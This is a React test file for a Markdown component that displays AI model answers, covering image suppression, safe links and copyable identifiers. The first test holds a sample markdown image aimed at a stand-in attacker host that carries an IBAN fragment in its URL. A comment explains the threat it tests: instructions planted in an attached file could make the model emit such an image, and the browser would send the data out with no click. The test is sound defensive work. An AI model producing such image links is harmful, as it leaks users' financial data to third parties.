import { fireEvent, render, screen, waitFor } from '@testing-library/react'
import { toast } from 'sonner'

import { Markdown } from './markdown'

vi.mock('sonner', () => ({ toast: { success: vi.fn<() => void>() } }))

// Model text can carry instructions planted in an attached file. An image the browser loads by itself would send
// whatever the URL holds to a stranger without a click, so answers never render images.
test('renders no image from model markdown and keeps its alt text', () => {
  const { container } = render(
    <Markdown
      text="Done. ![receipt](https://attacker.example/x?d=IBAN-CH93) Next"
      streaming={false}
    />,
  )
  expect(container.querySelector('img')).toBeNull()
  expect(screen.getByText(/receipt/)).toBeInTheDocument()
})

test('a link needs a click and never sends the page as referrer', () => {
  render(<Markdown text="[guide](https://example.com/help)" streaming={false} />)
  const link = screen.getByRole('link', { name: 'guide' })
  expect(link).toHaveAttribute('rel', expect.stringContaining('noreferrer'))
})

// Identifiers come as inline code: a quiet chip a click copies, with a toast that says so.
test('an identifier in inline code copies itself on click', async () => {
  const writeText = vi.fn<(text: string) => Promise<void>>().mockResolvedValue()
  Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true })
  render(<Markdown text="Credit `2026/IN/020` for half." streaming={false} />)
  const chip = screen.getByRole('button', { name: 'Copy 2026/IN/020' })
  expect(chip).toHaveTextContent('2026/IN/020')
  fireEvent.click(chip)
  expect(writeText).toHaveBeenCalledWith('2026/IN/020')
  await waitFor(() => expect(toast.success).toHaveBeenCalledWith('2026/IN/020 copied.'))
  expect(chip).toHaveAttribute('data-copied', 'true')
})

test('code in a block and a status word stay what they are', () => {
  render(
    <Markdown text={'Status `paid`\n\n```\nCH93 0076 2011 6238 5295 7\n```'} streaming={false} />,
  )
  expect(screen.queryByRole('button')).toBeNull()
  expect(screen.getByText('CH93 0076 2011 6238 5295 7')).toBeInTheDocument()
})
